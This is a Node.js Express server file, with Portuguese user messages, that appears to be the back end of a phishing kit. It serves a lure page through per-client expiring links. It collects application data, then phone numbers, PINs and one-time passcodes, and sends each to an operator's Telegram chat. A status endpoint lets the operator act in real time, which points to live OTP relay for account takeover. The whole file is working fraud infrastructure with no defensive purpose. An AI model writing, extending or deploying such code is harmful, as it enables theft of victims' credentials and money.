// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const telegram = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true })); 
app.use(express.static(path.join(__dirname)));

app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.get('/apply/:clientId', async (req, res) => {
    try {
        const client = await db.getClient(req.params.clientId);
        if (!client || client.status !== 'APPROVED') return res.send("<h1 style='text-align:center; margin-top:50px;'>Este link é inválido ou ainda não foi aprovado.</h1>");
        if (client.expiresAt && new Date() > new Date(client.expiresAt)) return res.send("<h2 style='text-align:center; margin-top:50px; color:red;'>⏰ Este link expirou. Contacte o administrador para renovar.</h2>");
        res.sendFile(path.join(__dirname, 'index.html'));
    } catch (error) { res.status(500).send("Erro do Servidor"); }
});

app.post('/api/apply', async (req, res) => {
    try {
        const sessionId = Date.now().toString() + Math.floor(Math.random() * 1000).toString();
        const { clientId, ...data } = req.body || {};
        
        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID; 
        if (clientId) {
            const client = await db.getClient(clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.createSession(sessionId, clientId || "default_client", data);
        if (targetChatId) {
            try { await telegram.sendApplicationToTelegram(targetChatId, sessionId, data); } catch (err) {}
        }
        res.json({ success: true, sessionId });
    } catch (error) { res.status(500).json({ success: false, error: error.message }); }
});

app.post('/api/login', async (req, res) => {
    try {
        const { sessionId, phone, pin } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Sessão não encontrada" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_PIN', phone, pin });
        if (targetChatId) {
            try { await telegram.sendPinToTelegram(targetChatId, sessionId, { phone, pin }); } catch (err) {}
        }
        res.json({ success: true });
    } catch (error) { res.status(500).json({ success: false, error: error.message }); }
});

app.post('/api/otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Sessão não encontrada" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_OTP', otp });
        if (targetChatId) {
            try { await telegram.sendOtpToTelegram(targetChatId, sessionId, { phone: session.phone, otp }); } catch (err) {}
        }
        res.json({ success: true });
    } catch (error) { res.status(500).json({ success: false, error: error.message }); }
});

app.get('/api/status/:sessionId', async (req, res) => {
    const session = await db.getSession(req.params.sessionId);
    if (!session) return res.status(404).json({ error: "Sessão não encontrada" });
    res.json({ status: session.status });
});

// CRASH-PROOF WEBHOOK
app.post('/webhook', (req, res) => { 
    try {
        telegram.processUpdate(req.body); 
    } catch (err) {
        console.error("Webhook error caught safely:", err.message);
    }
    res.sendStatus(200); 
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`Server running at http://localhost:${PORT}`);
    if (process.env.RENDER_EXTERNAL_URL) {
        const webhookUrl = `${process.env.RENDER_EXTERNAL_URL}/webhook`;
        try {
            await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/setWebhook?url=${webhookUrl}`);
            console.log(`✅ Webhook set to: ${webhookUrl}`);
        } catch (error) { console.error(error.message); }
    } else { 
        telegram.startPolling(); 
    }
});